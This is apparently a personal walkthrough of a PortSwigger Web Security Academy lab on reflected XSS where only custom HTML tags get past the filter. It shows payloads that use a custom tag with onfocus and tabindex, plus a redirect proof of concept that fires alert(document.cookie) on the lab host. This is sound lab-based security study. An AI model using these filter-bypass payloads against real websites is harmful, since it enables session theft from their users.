---
title: "XSS Reflected with Only Custom Tags | PortSwigger"
description: >-
  XSS Reflected with Only Custom Tags notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS Reflected with Only Custom Tags

### Reflected XSS Into HTML Context with All Tags Blocked Except Custom Ones

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-HTML-context-with-all-standard-tags-blocked" %}

This application blocks all "classic" HTML tags; Only custom elements are allowed. The goal of the lab is to inject a custom tag that automatically executes `alert(document.cookie)` (here you want to steal the session cookie via the alert).

Observations and approach (reworded)

* As all standard tags are filtered, the technique is to define/insert a custom tag that the browser will accept.
* A custom tag may contain event managers — but some events only occur if the element can receive focus.
* Custom items are not focalisable by default; It is therefore necessary to force the focus by adding `tabindex=1` in order for the related event to run when interacting (e.g. by clicking or tabulating).

<figure><img src="../../.gitbook/assets/{47A4F8DD-C576-40C6-95DC-61E37BF73CED}.png" alt=""><figcaption></figcaption></figure>

1. Simple tag — non-focusable (does not execute alert):

```javascript
<jordan onfocus=alert(0)>HELLO
```

2. Same tag, made focalisable with `tabindex` — `onfocus` works:

```javascript
<jordan onfocus=alert(0) tabindex=1>HELLO
```

<figure><img src="../../.gitbook/assets/{CF497047-9854-4EB4-ABF3-0C2C4E2A8C28}.png" alt=""><figcaption></figcaption></figure>

Final Proof of Concept (exfiltration via redirection)

* We build a URL that injects the custom tag with a `onfocus` calling `alert(document.cookie)` and force the focus by `tabindex=1`.
* Example payload to send to the victim (injection URL-encoded in the `search` parameter):

{% code overflow="wrap" %}
```javascript
<script>
location = 'https://0a07009c03dde34d825bba7b0028004d.web-security-academy.net/?search=%3Cjordan%20id=x%20onfocus=alert(document.cookie)%20tabindex=1%3E#x';
</script>
```
{% endcode %}
